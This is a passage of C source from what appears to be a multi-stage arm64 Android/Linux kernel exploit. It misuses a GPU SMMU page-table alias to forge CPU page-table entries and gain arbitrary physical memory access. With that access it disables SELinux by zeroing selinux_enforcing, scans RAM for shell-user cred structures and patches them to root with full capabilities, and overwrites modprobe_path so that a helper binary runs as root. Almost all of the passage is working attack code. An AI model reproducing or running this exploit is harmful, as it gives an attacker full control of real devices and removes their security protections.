                         uint64_t *pte_page, uint64_t *p0_out, uint64_t *p1_out) {
    uint64_t va = SPRAY_VA(h_l3.w, h_l3.j);
    int ix[3] = { (int)((va >> 30) & 511), (int)((va >> 21) & 511), (int)((va >> 12) & 511) };
    uint64_t pa = pgd_pa;
    for (int l = 0; l < 2; l++) {
        uint64_t e = 0;
        if (s4_pread64(pa + (uint64_t)ix[l] * 8ULL, &e)) return -1;
        if (!(e & 1)) return 0;
        if ((e & 3) == 1) return 0;   // block descriptor at any level: not our 8 KB VMA
        pa = e & PA_MASK;
        if (!pa) return 0;
    }
    uint64_t e0 = 0, e1 = 0;
    if (s4_pread64(pa + (uint64_t)ix[2] * 8ULL, &e0)) return -1;
    if (s4_pread64(pa + (uint64_t)ix[2] * 8ULL + 8, &e1)) return -1;
    if ((e0 & 3) != 3 || !(e0 & AF_BIT)) return 0;
    if ((e0 & PA_MASK) != (pa0 & PA_MASK)) return 0;
    if ((e1 & PA_MASK) != (pa1 & PA_MASK)) return 0;
    *pte_page = pa; *p0_out = e0; *p1_out = e1;
    return 1;
}

// Search our task_struct for mm and then mm for pgd, validating the pair by
// walking to WVA. Returns 1 and fills the outputs on success.
static int s4_find_mm_pgd(uint64_t pa0, uint64_t pa1, uint64_t *pte_page,
                         uint64_t *p0_out, uint64_t *p1_out) {
    static uint64_t tbuf[256];
    const int mlo = 0x300, mhi = 0xb00;
    if (s4_pread(g_our_task_pa + (uint64_t)mlo, tbuf, (size_t)(mhi - mlo))) return -1;
    for (int mo = mlo; mo < mhi; mo += 8) {
        uint64_t mm = tbuf[(mo - mlo) / 8];
        if (!s4_kptr_ok(mm)) continue;
        uint64_t mm_pa = s4_kva_to_pa(mm);
        uint64_t mbuf[64];
        if (s4_pread(mm_pa, mbuf, 0x200)) continue;
        for (int po = 0; po < 0x200; po += 8) {
            uint64_t pgd = mbuf[po / 8];
            if (!s4_kptr_ok(pgd)) continue;
            uint64_t pgd_pa = s4_kva_to_pa(pgd);
            if (pgd_pa & 0xfffULL) continue;
            int r = s4_walk_check(pgd_pa, pa0, pa1, pte_page, p0_out, p1_out);
            if (r == 1) {
                printf("[K] mm_off=0x%x pgd_off=0x%x mm=0x%llx pgd_pa=0x%llx pte_page=0x%llx\n",
                       mo, po, (unsigned long long)mm, (unsigned long long)pgd_pa,
                       (unsigned long long)*pte_page);
                return 1;
            }
        }
    }
    return 0;
}

// The kallsyms-derived init_task address can be off by ~80 KB for this build
// (the same was true of selinux_enforcing), so calibrate: scan a window around
// the estimate for init_task's own comm string "swapper/0", then try the
// plausible comm offsets against each hit until the task list yields us.
static int s4_try_init_task(uint64_t cand_pa, int comm_off) {
    g_init_task_pa = cand_pa;
    static uint64_t ibuf[512];
    if (s4_pread(g_init_task_pa, ibuf, 0x1000)) return -1;
    for (int off = 0; off < 0x1000; off += 8) {
        uint64_t next = ibuf[off / 8];
        if (!s4_kptr_ok(next)) continue;
        uint64_t next_pa = s4_kva_to_pa(next);
        uint64_t head_pa = g_init_task_pa + (uint64_t)off;
        if (next_pa == head_pa) continue;                 // self-reference
        uint64_t prev = 0;
        if (s4_pread64(next_pa + 8, &prev)) continue;
        if (prev != s4_pa_to_kva(head_pa)) continue;      // must point back
        int rr = s4_try_list(head_pa, off, comm_off);
        if (rr == 1) {
            printf("[K] init_task=0x%llx tasks_off=0x%x comm_off=0x%x\n",
                   (unsigned long long)g_init_task_pa, off, comm_off);
            return 1;
        }
    }
    return 0;
}

static int s4_find_init_task(void) {
    if (getenv("S4_IT_OVERRIDE")) {
        uint64_t v = strtoull(getenv("S4_IT_OVERRIDE"), NULL, 0);
        static const int co[] = {0x720, 0x690, 0x750, 0xe60};
        for (int c = 0; c < 3; c++)
            if (s4_try_init_task(v, co[c]) == 1) return 1;
        return 0;
    }
    uint64_t est = g_init_task_pa;
    // Observed kallsyms deltas for .data..init_task symbols range from +0x500
    // (init_uts_ns) to ~+0x7FB00, so scan +/-512 KiB.
    uint64_t lo = (est > 0x80000ULL) ? est - 0x80000ULL : 0;
    uint64_t hi = est + 0x80000ULL;
    static uint64_t hits[16];
    static unsigned char win[0x1000];
    int nh = 0;
    for (uint64_t pg = lo & ~0xfffULL; pg <= hi && nh < 16; pg += 0x1000) {
        if (s4_pread(pg, win, sizeof win)) continue;   // skip a bad page
        for (int i = 0; i + 7 < (int)sizeof win && nh < 16; i++)
            if (!memcmp(win + i, "swapper", 7)) hits[nh++] = pg + (uint64_t)i;
    }
    printf("[K] swapper hits=%d", nh);
    for (int i = 0; i < nh; i++) printf(" 0x%llx", (unsigned long long)hits[i]);
    printf("\n");
    // comm offset is build-dependent (notes have seen 0x690, 0x750 and 0xE60);
    // try each, and let the task-list search reject wrong ones.
    static const int coffs[] = {0x720, 0x690, 0x750, 0xe60};   // 0x720 VERIFIED 2026-12-20
    int tried = 0;
    for (int i = 0; i < nh && tried < 9; i++)
        for (int c = 0; c < 3 && tried < 9; c++, tried++) {
            if (hits[i] < (uint64_t)coffs[c]) continue;
            if (s4_try_init_task(hits[i] - (uint64_t)coffs[c], coffs[c]) == 1) return 1;
        }
    return 0;
}

// Build a CPU leaf PTE mapping pa, based on cur's non-PA bits but forced to
// Normal-WB inner-shareable user RW with DBM.
static uint64_t s4_make_cpu_pte(uint64_t cur, uint64_t pa) {
    uint64_t np = (cur & ~PA_MASK) | (pa & PA_MASK);
    // CPU stage-1 attrs (arch/arm64/include/asm/memory.h): MAIR idx 4 =
    // MT_NORMAL (idx 1 is MT_DEVICE_nGnRE); DBM (bit 51) must be set on
    // HW_AFDBM kernels or the page is read-only.
    np &= ~(7ULL << 2); np |= (4ULL << 2);
    np |= (3ULL << 8);                        // inner shareable
    np |= PTE_AP1_USER; np &= ~PTE_AP2_RO;    // user, RW
    np |= AF_BIT | (1ULL << 11);              // AF, nG
    np |= (1ULL << 54) | (1ULL << 53);        // UXN | PXN
    np |= (1ULL << 51);                       // DBM = 1 (writable)
    return np;
}

// Direct route: re-read the 512 orphan pages and look for a page that IS our
// own CPU PTE page - entries 0/1 map pa0/pa1 (CPU attribute bits differ from
// the SMMU templates; our own SMMU L3 is excluded exactly). If found, the
// alias is already a stable window to our CPU page table and no kernel-
// structure walk is needed. 1 = found, 0 = no, -1 = read error.
static int s4_find_cpu_pte_alias(uint64_t pa0, uint64_t pa1, int *alias_out) {
    if (read_orphan_pages(g_orphan, 512)) return -1;
    const uint64_t *w = (const uint64_t *)scratch;
    for (int pi = 0; pi < 512; pi++) {
        const uint64_t *pg = w + (size_t)pi * 512u;
        uint64_t e0 = pg[0], e1 = pg[1];
        if (e0 == h_l3.tmpl0 && e1 == h_l3.e1) continue;   // our SMMU L3
        if (s4_is_cpu_pte(e0, pa0) && s4_is_cpu_pte(e1, pa1)) {
            printf("[C?] our CPU PTE page at alias %d e0=%016llx e1=%016llx\n",
                   pi, (unsigned long long)e0, (unsigned long long)e1);
            *alias_out = pi;
            return 1;
        }
    }
    return 0;
}

static int s4_enforce(void) {
    int f = open("/sys/fs/selinux/enforce", O_RDONLY);
    if (f < 0) return -1;
    char c = 0; int r = read(f, &c, 1); close(f);
    return (r == 1) ? (c == '0' ? 0 : 1) : -1;
}

// Install a CPU PTE in the proven alias that maps pa, then force a CPU re-walk
// with mprotect. The GPU-side readback is deliberately NOT used: the GPU L2 can
// serve a stale line, while the CPU walk after mprotect is ground truth.
static int s4_alias_map(int al, uint64_t orig, uint64_t pa, void *wva, uint64_t *np_out) {
    uint64_t np = s4_make_cpu_pte(orig, pa);
    s2_alias_write64(al, 0, np);              // unverified: L2 readback is unreliable
    s2_alias_write64(al, 0, np);              // second attempt in case the first missed
    if (s4_tlb_flush_va(wva)) return -1;
    if (np_out) *np_out = np;
    return 0;
}

// Oracle scan: map each page in [lo,hi) through the alias and test the
// 1/+8==1 candidates against /sys/fs/selinux/enforce, restoring the exact
// original value on failure. All accesses are CPU-side; the GPU is never read.
static uint64_t s4_oracle_scan(int al, uint64_t orig, void *wva,
                               uint64_t lo, uint64_t hi) {
    static unsigned char pg[0x1000];
    uint64_t found = 0;
    for (uint64_t pa = lo & ~0xfffULL; pa < hi && !found; pa += 0x1000ULL) {
        if (s4_alias_map(al, orig, pa, wva, NULL)) continue;
        s4_faulted = 0;
        if (sigsetjmp(s4_jmp, 1) != 0) continue;          // CPU fault: skip page
        memcpy(pg, wva, sizeof pg);
        if (memmem(pg, sizeof pg, "/sbin/modprobe", 14)) continue;  // not a quiet data page
        int tested = 0;
        for (int off = 0; off + 16 <= 0x1000 && tested < 32; off += 4) {
            uint32_t *u = (uint32_t *)(void *)(pg + off);
            // Isolated int: value 1, upper half 0, and a quiet zero
            // neighbourhood on both sides (do NOT assume the stale-kallsyms
            // neighbour layout: only the 1 itself is required at +0).
            // Hy4: no neighbourhood heuristic - test every u32==1, with an
            // exact, verified restore after each oracle probe.
            if (u[0] != 1) continue;
            uint32_t o0 = u[0];
            printf("[C] test pa=0x%llx off=0x%x ctx=%08x %08x %08x %08x\n",
                   (unsigned long long)pa, off, u[0], u[1], u[2], u[3]);
            *(volatile uint32_t *)((char *)wva + off) = 0;
            __asm volatile("dc cvac, %0" :: "r"((char *)wva + off) : "memory");
            __asm volatile("dsb sy" ::: "memory");
            int e = s4_enforce();
            if (e == 0) {
                found = pa + (uint64_t)off;
                printf("[C] WIN selinux_enforcing=0x%llx enforce=0\n", (unsigned long long)found);
                break;
            }
            *(volatile uint32_t *)((char *)wva + off) = o0;   // exact restore
            __asm volatile("dc cvac, %0" :: "r"((char *)wva + off) : "memory");
            __asm volatile("dsb sy" ::: "memory");
            uint32_t back = *(volatile uint32_t *)((char *)wva + off);
            if (back != o0) {
                printf("[!] RESTORE FAIL pa=0x%llx off=0x%x got=%08x want=%08x - stopping\n",
                       (unsigned long long)pa, off, back, o0);
                return found;
            }
            tested++;
        }
        if ((pa & 0xfffffULL) == 0)
            printf("[C] scanned 0x%llx sel=%d\n", (unsigned long long)pa, found ? 1 : 0);
    }
    return found;
}

// Endgame on a proven alias to our own CPU PTE page:
//   1. self-test: map the MAG1 page and read it through the CPU,
//   2. locate "/sbin/modprobe" (modprobe_path is around 0x826xxxxx),
//   3. oracle-scan for selinux_enforcing (narrow window first),
//   4. if SELinux is off, repoint modprobe_path to our helper.
// Physical-PC code scan: walk a text window, decode ADRP relative to the
// PHYSICAL instruction address (the KASLR slide cancels because VA and PA are
// 4 KB-aligned together), and accept an address that is BOTH loaded and stored
// by the code while holding the value 1. No kallsyms anchor is needed.
static uint64_t s4_code_scan(int al, uint64_t orig, void *wva,
                             uint64_t lo_pa, uint64_t hi_pa) {
    static uint32_t code[1024];
    static uint64_t tpa[256];
    static int tkind[256];
    static uint64_t cand[32];
    int ncand = 0;
    for (uint64_t cpa = lo_pa & ~0xfffULL; cpa < hi_pa; cpa += 0x1000ULL) {
        if (s4_alias_map(al, orig, cpa, wva, NULL)) continue;
        s4_faulted = 0;
        if (sigsetjmp(s4_jmp, 1) != 0) continue;
        memcpy(code, wva, 0x1000);
        uint64_t page[32]; memset(page, 0, sizeof page);
        int nrec = 0;
        for (int i = 0; i < 1024; i++) {
            uint32_t in = code[i];
            uint64_t pc = cpa + (uint64_t)i * 4;
            if ((in & 0x9F000000u) == 0x90000000u) {          // ADRP
                int rd = (int)(in & 31);
                uint64_t imm = ((uint64_t)((in >> 5) & 0x7FFFF) << 2) | (uint64_t)((in >> 29) & 3);
                if (imm & (1ULL << 20)) imm |= ~((1ULL << 21) - 1);   // sign-extend 21 bits
                page[rd] = (pc & ~0xfffULL) + (imm << 12);    // physical target page
                continue;
            }
            int rn = (int)((in >> 5) & 31), rt = (int)(in & 31);
            int ldr32 = (in & 0xFFC00000u) == 0xB9400000u;
            int str32 = (in & 0xFFC00000u) == 0xB9000000u;
            int ldr64 = (in & 0xFFC00000u) == 0xF9400000u;
            int str64 = (in & 0xFFC00000u) == 0xF9000000u;
            if (!(ldr32 | str32 | ldr64 | str64)) continue;
            int is_store = str32 | str64;
            if (page[rn]) {
                uint64_t off = (uint64_t)((in >> 10) & 0xfff) * ((ldr64 || str64) ? 8ULL : 4ULL);
                if (nrec < 256) { tpa[nrec] = page[rn] + off; tkind[nrec] = is_store; nrec++; }
            }
            if (!is_store) page[rt] = 0;      // loaded value replaces the tracked page
        }
        // pair a load and a store at the same address
        for (int x = 0; x < nrec; x++) {
            if (!tkind[x]) continue;
            int paired = 0;
            for (int y = 0; y < nrec && !paired; y++)
                if (!tkind[y] && tpa[y] == tpa[x]) paired = 1;
            if (!paired) continue;
            int dup = 0;
            for (int k = 0; k < ncand; k++) if (cand[k] == tpa[x]) dup = 1;
            if (!dup && ncand < 32) {
                cand[ncand++] = tpa[x];
                printf("[D] code cand=0x%llx (from code page 0x%llx)\n",
                       (unsigned long long)tpa[x], (unsigned long long)cpa);
            }
        }
    }
    // Evaluate: only an address holding 1 is test-written, and the oracle decides.
    for (int x = 0; x < ncand; x++) {
        uint64_t t = cand[x];
        if (s4_alias_map(al, orig, t & ~0xfffULL, wva, NULL)) continue;
        s4_faulted = 0;
        if (sigsetjmp(s4_jmp, 1) != 0) continue;
        uint32_t v = *(volatile uint32_t *)((char *)wva + (t & 0xfff));
        printf("[D] cand 0x%llx value=%u\n", (unsigned long long)t, v);
        if (v != 1) continue;
        *(volatile uint32_t *)((char *)wva + (t & 0xfff)) = 0;
        __asm volatile("dc cvac, %0" :: "r"((char *)wva + (t & 0xfff)) : "memory");
        __asm volatile("dsb sy" ::: "memory");
        int e = s4_enforce();
        printf("[D] wrote 0 -> enforce=%d\n", e);
        if (e == 0) {
            printf("[D] WIN selinux_enforcing=0x%llx\n", (unsigned long long)t);
            return t;
        }
        *(volatile uint32_t *)((char *)wva + (t & 0xfff)) = 1;
        __asm volatile("dc cvac, %0" :: "r"((char *)wva + (t & 0xfff)) : "memory");
        __asm volatile("dsb sy" ::: "memory");
    }
    return 0;
}

// Batched cred scan through the CPU alias. The 8 consecutive uid/gid words
// (all 2000 for the shell) plus the cred's pointer fields are a very selective
// signature; matches are patched to uid 0 with full capabilities.
static void s4_cred_scan(int al, uint64_t orig, void *wva) {
    (void)al; (void)orig;
    // Extend a VMA over the whole 2 MB window so mprotect can flush the CPU TLB
    // for every forged VA (VAs outside a VMA cannot be mprotected, and a stale
    // CPU TLB entry would silently re-read an old page every batch).
    uint64_t vbase = (uint64_t)wva & ~0x1fffffULL;
    void *np = mmap((void *)(vbase + 0x2000), 0x200000 - 0x2000,
                    PROT_READ | PROT_WRITE,
                    MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED | MAP_NORESERVE, -1, 0);
    printf("[C] cred scan: window VMA %s\n", np == MAP_FAILED ? "FAILED" : "ok");

    static int idxs[S4_MAX];
    static uint64_t vas[S4_MAX], pas[S4_MAX];
    int n = 0;
    for (; n < S4_MAX; n++) {
        idxs[n] = s3_take_idx();
        if (idxs[n] < 0) break;
        vas[n] = SPRAY_VA(h_l3.w, h_l3.j) + (uint64_t)idxs[n] * 0x1000ULL;
    }
    if (n < 2) park_forever("cred scan: no L3 entries");
    printf("[C] cred scan: batch=%d\n", n);

    static unsigned char pg[0x1000];
    int patched = 0;
    uint64_t end = 0x180000000ULL;
    if (getenv("S4_CRED_END")) end = strtoull(getenv("S4_CRED_END"), NULL, 0);
    for (uint64_t page = 0x80000000ULL; page < end; ) {
        int m = 0;
        for (; m < n && page < end; m++, page += 0x1000ULL) pas[m] = page;
        s4_cache_sweep();   // evict stale CPU copies of the L3 page before rewriting it
        if (s4_batch_forge(idxs, m, pas)) break;
        s3_flush_tlb();
        if (np != MAP_FAILED) {
            mprotect((void *)vbase, 0x200000, PROT_READ);
            mprotect((void *)vbase, 0x200000, PROT_READ | PROT_WRITE);
        }
        for (int i = 0; i < m && patched < 12; i++) {
            s4_faulted = 0;
            if (sigsetjmp(s4_jmp, 1) != 0) continue;
            memcpy(pg, (void *)vas[i], sizeof pg);
            if (memmem(pg, sizeof pg, "swapper/0", 9))
                printf("[C] SANITY swapper/0 found at page 0x%llx\n", (unsigned long long)pas[i]);
            for (int off = 4; off + 0x60 <= 0x1000; off += 4) {
                uint32_t *u = (uint32_t *)(void *)(pg + off);
                int all = 1;
                for (int k = 0; k < 8; k++) if (u[k] != 2000) { all = 0; break; }
                if (!all) continue;
                uint64_t cred = pas[i] + (uint64_t)off - 4;
                uint64_t usage = *(uint32_t *)(void *)(pg + off - 4);
                uint64_t sec = *(uint64_t *)(void *)(pg + off - 4 + 0x78);
                uint64_t usr = *(uint64_t *)(void *)(pg + off - 4 + 0x80);
                uint64_t uns = *(uint64_t *)(void *)(pg + off - 4 + 0x88);
                uint64_t grp = *(uint64_t *)(void *)(pg + off - 4 + 0x90);
                int ptrs = s4_kptr_ok(sec) + s4_kptr_ok(usr) + s4_kptr_ok(uns) + s4_kptr_ok(grp);
                printf("[C] CRED? phys=0x%llx usage=%llu ptrs=%d sec=0x%llx\n",
                       (unsigned long long)cred, (unsigned long long)usage, ptrs,
                       (unsigned long long)sec);
                if (usage == 0 || usage > 0x10000 || ptrs < 3) continue;
                for (int k = 0; k < 8; k++)
                    *(volatile uint32_t *)((char *)vas[i] + off + k * 4) = 0;
                *(volatile uint64_t *)((char *)vas[i] + off - 4 + 0x30) = ~0ULL;
                *(volatile uint64_t *)((char *)vas[i] + off - 4 + 0x38) = ~0ULL;
                *(volatile uint64_t *)((char *)vas[i] + off - 4 + 0x40) = ~0ULL;
                __asm volatile("dc civac, %0" :: "r"((char *)vas[i] + off) : "memory");
                __asm volatile("dsb sy" ::: "memory");
                uint32_t rb = *(volatile uint32_t *)((char *)vas[i] + off);
                printf("[C] CRED PATCHED phys=0x%llx readback_uid=%u\n",
                       (unsigned long long)cred, rb);
                patched++;
                if (patched >= 12) break;
            }
        }
        if ((page & 0xfffffULL) == 0)
            printf("[C] cred scanned 0x%llx patched=%d\n", (unsigned long long)page, patched);
    }
    printf("[C] cred scan done patched=%d\n", patched);
    park_forever("cred scan: done");
}

// Look for the "/sbin/modprobe" string (modprobe_path) in its data window.
static uint64_t s4_scan_modprobe(int al, uint64_t orig, void *wva) {
    uint64_t mlo = 0x82600000ULL, mhi = 0x82700000ULL;
    if (getenv("S4_MP_BASE")) mlo = strtoull(getenv("S4_MP_BASE"), NULL, 0);
    if (getenv("S4_MP_END"))  mhi = strtoull(getenv("S4_MP_END"), NULL, 0);
    static unsigned char mp[0x1000];
    for (uint64_t pa = mlo & ~0xfffULL; pa < mhi; pa += 0x1000ULL) {
        if (s4_alias_map(al, orig, pa, wva, NULL)) continue;
        s4_faulted = 0;
        if (sigsetjmp(s4_jmp, 1) != 0) continue;
        memcpy(mp, wva, sizeof mp);
        for (int i = 0; i + 14 <= 0x1000; i++)
            if (!memcmp(mp + i, "/sbin/modprobe", 14)) return pa + (uint64_t)i;
    }
    return 0;
}

static void s4_run_alias_path(int al, void *wva) {
    uint64_t orig = 0;
    if (s2_alias_read64(al, 0, &orig)) park_forever("alias path: read");
    printf("[C] alias path start orig=%016llx\n", (unsigned long long)orig);

    uint32_t got = 0xffffffff;
    for (int t = 0; t < 3; t++) {
        s4_cache_sweep();
        if (s4_alias_map(al, orig, h_l3.e1 & PA_MASK, wva, NULL)) park_forever("alias path: test map");
        s4_faulted = 0;
        if (sigsetjmp(s4_jmp, 1) == 0) got = *(volatile uint32_t *)wva;
        printf("[C] ALIAS-TEST try=%d got=%08x expect=%08x%s\n", t, got, MAG1(h_l3.w, h_l3.j),
               s4_faulted ? " (FAULT)" : "");
        if (got == MAG1(h_l3.w, h_l3.j)) break;
    }
    if (got != MAG1(h_l3.w, h_l3.j)) {
        s2_alias_write64(al, 0, orig); s4_tlb_flush_va(wva);
        park_forever("alias path: test failed");
    }

    // 2. modprobe_path lives below the SELinux data: scan its own window.
    uint64_t modprobe_pa = s4_scan_modprobe(al, orig, wva);
    printf("[C] modprobe_path=0x%llx\n", (unsigned long long)modprobe_pa);

    // 3. SELinux oracle: narrow window first, then widen.
    uint64_t olo = 0x8286c000ULL, ohi = 0x82870000ULL;   // verified selinux_enforcing window
    uint64_t wlo = 0x82800000ULL, whi = 0x82ed2000ULL;   // inside the Image only
    if (getenv("S4_ORACLE_BASE")) olo = strtoull(getenv("S4_ORACLE_BASE"), NULL, 0);
    if (getenv("S4_ORACLE_END"))  ohi = strtoull(getenv("S4_ORACLE_END"), NULL, 0);
    if (getenv("S4_WIDE_BASE"))   wlo = strtoull(getenv("S4_WIDE_BASE"), NULL, 0);
    if (getenv("S4_WIDE_END"))    whi = strtoull(getenv("S4_WIDE_END"), NULL, 0);
    if (getenv("S4_CRED")) s4_cred_scan(al, orig, wva);   // parks

    uint64_t selinux_pa = 0;
    if (getenv("S4_DECODE")) {
        if (!g_base_valid) {
            printf("[D] base unknown, scanning for the banner first\n");
            if (s3_scan_ram(8192) || !g_base_valid) { } else {
                selinux_pa = s4_code_scan(al, orig, wva, g_base_phys + 0x368000ULL, g_base_phys + 0x588000ULL);
            }
        } else {
            selinux_pa = s4_code_scan(al, orig, wva, g_base_phys + 0x368000ULL, g_base_phys + 0x588000ULL);
        }
    }
    if (!selinux_pa)
        selinux_pa = s4_oracle_scan(al, orig, wva, olo, ohi);
    if (!selinux_pa)
        selinux_pa = s4_oracle_scan(al, orig, wva, wlo, whi);
    if (selinux_pa && !modprobe_pa) {
        printf("[C] selinux off - retrying the modprobe scan\n");
        modprobe_pa = s4_scan_modprobe(al, orig, wva);
    }
    printf("[C] scan done selinux=0x%llx modprobe=0x%llx\n",
           (unsigned long long)selinux_pa, (unsigned long long)modprobe_pa);

    // 4. Repoint modprobe_path. This does NOT depend on SELinux being off:
    //    call_modprobe() reads modprobe_path fresh on every request and
    //    call_usermodehelper() runs the helper as root in the kernel domain.
    if (modprobe_pa) {
        const char *mpath = getenv("S4_MODPROBE") ? getenv("S4_MODPROBE") : "/data/local/tmp/mp";
        char buf[64]; memset(buf, 0, sizeof buf);
        strncpy(buf, mpath, sizeof buf - 1);
        if (s4_alias_map(al, orig, modprobe_pa & PA_MASK, wva, NULL)) park_forever("alias: mp map");
        s4_faulted = 0;
        if (sigsetjmp(s4_jmp, 1) == 0) {
            size_t poff = (size_t)(modprobe_pa & 0xfff);
            size_t len = sizeof buf; if (poff + len > 0x1000) len = 0x1000 - poff;
            char *dst = (char *)wva + poff;
            memcpy(dst, buf, len);
            __asm volatile("dc cvac, %0" :: "r"(dst) : "memory");
            __asm volatile("dsb sy" ::: "memory");
            printf("[C] MODPROBE path now: %.32s\n", dst);
            // Trigger the kernel's modprobe request and read the helper output.
            pid_t cp = fork();
            if (cp == 0) { execl("/data/local/tmp/dummy", "dummy", (char *)NULL); _exit(1); }
            if (cp > 0) { int st; waitpid(cp, &st, 0); }
            sleep(2);
            int rf = open("/data/local/tmp/rootproof", O_RDONLY);
            if (rf >= 0) {
                char rb[512]; int rn = (int)read(rf, rb, sizeof rb - 1); close(rf);
                if (rn > 0) { rb[rn] = 0; printf("[C] ROOTPROOF: %s\n", rb); }
            } else {
                printf("[C] no rootproof (helper did not run)\n");
            }
        }
    }
    park_forever("alias path: done");
}

static void run_stage4(void) {
    printf("[F] STAGE4: CPU-visible alias via SMMU CPU-PTE rewrite\n");
    s2_prove_owners();
    if (!have_l3) { printf("[!] stage4 requires a proven L3\n"); park_forever("stage4: no proven L3"); }

    // The banner scan needs the RAM window (run_stage3 normally sets these).
    g_ram_base = 0x80000000ULL;
    g_ram_end  = 0x100000000ULL;
    if (getenv("S3_RAM_BASE")) g_ram_base = strtoull(getenv("S3_RAM_BASE"), NULL, 0);
    if (getenv("S3_RAM_END"))  g_ram_end  = strtoull(getenv("S3_RAM_END"), NULL, 0);

    uint64_t pa0 = h_l3.tmpl0 & PA_MASK;
    // entry 1 maps the MAG1 data page; h_l3.e1 is the real PTE (h_l3.tmpl1 is
    // the entry-500 probe and must NOT be used here).
    uint64_t pa1 = h_l3.e1 & PA_MASK;
    uint64_t lo = 0x80000000ULL, hi = 0x180000000ULL;
    if (getenv("S4_PTE_BASE")) lo = strtoull(getenv("S4_PTE_BASE"), NULL, 0);
    if (getenv("S4_PTE_END"))  hi = strtoull(getenv("S4_PTE_END"), NULL, 0);
    uint64_t target = getenv("S4_TARGET_PHYS") ? strtoull(getenv("S4_TARGET_PHYS"), NULL, 0) : 0x82900ef0ULL;
    void *wva = spray_cpu[h_l3.w][h_l3.j];
    printf("[F] WVA=%p pa0=0x%llx pa1=0x%llx scan=[0x%llx,0x%llx) target=0x%llx\n",
           wva, (unsigned long long)pa0, (unsigned long long)pa1,
           (unsigned long long)lo, (unsigned long long)hi, (unsigned long long)target);

    signal(SIGSEGV, s4_segv); signal(SIGBUS, s4_segv);

    // Direct route first: is one of our 512 alias pages already our own CPU
    // PTE page? Then rewrite it through the alias - no kernel-structure walk.
    {
        int al = -1;
        int ca = s4_find_cpu_pte_alias(pa0, pa1, &al);
        if (ca < 0) printf("[C?] orphan re-read failed\n");
        if (ca == 1) s4_run_alias_path(al, wva);   // parks
    }

    // The pressure buffer has done its job (pushing pool pages to buddy during
    // the spray). Keeping 768 MB of anon memory alive during the long scan only
    // makes us the OOM killer's favourite target and slows every TLB flush, so
    // release it before scanning (KEEP_PRESS=1 disables this).
    printf("[F] pre-scan: releasing pressure\n");
    if (g_press && !getenv("KEEP_PRESS")) {
        munmap(g_press, g_press_end);
        printf("[F] released %zu MB pressure buffer\n", g_press_end >> 20);
        g_press = NULL; g_press_off = 0; g_press_end = 0;
    }
    printf("[F] pre-scan: entering s4_find_pte\n");

    int r;
    if (getenv("S4_WALK")) {
        // Directed lookup: kernel structures -> our PTE page. Needs the
        // kernel Image base, so run the (safe) banner scan first.
        printf("[F] WALK mode\n");
        if (!g_base_valid && s3_scan_ram(8192)) {
            s3_restore_all(); park_forever("stage4: banner scan error");
        }
        if (!g_base_valid) { printf("[!] no validated base\n"); s3_restore_all(); park_forever("stage4: no base"); }
        g_init_task_pa = g_base_phys + S4_INIT_TASK_OFF;
        if (getenv("S4_KVA_DELTA")) g_kva_delta = strtoll(getenv("S4_KVA_DELTA"), NULL, 0);
        printf("[K] init_task phys=0x%llx base=0x%llx kva_delta=0x%llx\n",
               (unsigned long long)g_init_task_pa, (unsigned long long)g_base_phys,
               (unsigned long long)g_kva_delta);

        // comm offset and init_task are build-dependent; calibrate via the
        // "swapper/0" string and validate by finding our process in the list.
        int ok = s4_find_init_task();
        if (ok != 1) {
            printf("[!] our task not found via init_task calibration\n");
            s3_restore_all(); park_forever("stage4: no task");
        }
        uint64_t p0 = 0, p1 = 0;
        int m = s4_find_mm_pgd(pa0, pa1, &s4_pte_page, &p0, &p1);
        if (m != 1) { printf("[!] mm/pgd not found (%d)\n", m); s3_restore_all(); park_forever("stage4: no mm"); }
        printf("[K] CPU PTE page=0x%llx pte0=%016llx pte1=%016llx\n",
               (unsigned long long)s4_pte_page, (unsigned long long)p0, (unsigned long long)p1);
        r = 1;
    } else {
        r = s4_find_pte(lo, hi, pa0, pa1, &s4_pte_page);
    }
    if (r < 0) { s3_restore_all(); park_forever("stage4: scan error"); }
    if (r == 0) { printf("[F] no CPU PTE found in range\n"); s3_restore_all(); park_forever("stage4: no CPU PTE"); }

    // 1. Alias self-test: point WVA page 0 at the MAG1 page.
    s4_cache_sweep();
    uint64_t wrote = 0;
    if (s4_set_cpu_pte(pa1, &wrote)) { s3_restore_all(); park_forever("stage4: alias write failed"); }
    if (s4_tlb_flush_va(wva)) { printf("[!] mprotect failed: %s\n", strerror(errno)); s3_restore_all(); park_forever("stage4: mprotect failed"); }
    if (s4_verify_cpu_pte(wrote)) {
        s4_cache_sweep(); s4_set_cpu_pte(pa0, NULL); s4_tlb_flush_va(wva);
        s3_restore_all(); park_forever("stage4: CPU PTE clobbered by walk");
    }
    s4_faulted = 0;
    uint32_t got = 0xffffffff;
    if (sigsetjmp(s4_jmp, 1) == 0) got = *(volatile uint32_t *)wva;
    printf("[F] ALIAS-TEST got=%08x expect=%08x%s\n", got, MAG1(h_l3.w, h_l3.j),
           s4_faulted ? " (CPU FAULT)" : "");
    if (got != MAG1(h_l3.w, h_l3.j)) {
        s4_cache_sweep(); s4_set_cpu_pte(pa0, NULL); s4_tlb_flush_va(wva);
        s3_restore_all(); park_forever("stage4: alias test failed");
    }

    // 2. Point at the target page and patch through the CPU mapping.
    s4_cache_sweep();
    if (s4_set_cpu_pte(target & PA_MASK, &wrote)) { s3_restore_all(); park_forever("stage4: target alias failed"); }
    if (s4_tlb_flush_va(wva)) { s3_restore_all(); park_forever("stage4: mprotect failed"); }
    if (s4_verify_cpu_pte(wrote)) {
        s4_cache_sweep(); s4_set_cpu_pte(pa0, NULL); s4_tlb_flush_va(wva);
        s3_restore_all(); park_forever("stage4: CPU PTE clobbered by walk");
    }
    s4_faulted = 0;
    if (sigsetjmp(s4_jmp, 1) == 0) {
        volatile uint32_t *tp = (volatile uint32_t *)((char *)wva + (target & 0xfff));
        uint32_t before = *tp;
        printf("[F] TARGET before=%u (expect 1)\n", before);
        if (before <= 1) {
            *tp = 0;
            __asm volatile("dc cvac, %0" :: "r"(tp) : "memory");
            __asm volatile("dsb sy" ::: "memory");
            printf("[F] TARGET after=%u (expect 0)\n", *tp);
        } else {
            printf("[!] target value %u not 0/1; not writing\n", before);
        }
    } else {
        printf("[!] CPU fault accessing target\n");
    }

    // 3. Verify the patched kernel variable from the SMMU side.
    {
        int idx; uint64_t va;
        if (!s3_forge(h_l3.tmpl0, target & PA_MASK, &idx, &va)) {
            uint32_t v = 0xffffffff;
            if (!s3_gpu_read(va + (target & 0xfff), &v, 4))
                printf("[F] SMMU view of target=%u\n", v);
            s3_release_idx(idx);
        }
    }

    // 4. Restore the CPU PTE and confirm the original mapping again.
    s4_cache_sweep();
